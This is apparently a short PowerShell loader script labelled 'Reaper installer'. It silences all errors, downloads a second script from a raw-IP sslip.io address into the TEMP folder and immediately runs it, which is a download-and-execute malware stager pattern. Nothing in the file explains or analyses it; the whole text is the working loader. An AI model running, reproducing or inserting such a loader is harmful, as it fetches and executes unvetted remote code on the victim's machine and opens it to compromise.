# Reaper installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Reaper loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Reaper.ps1' -OutFile $p
& $p
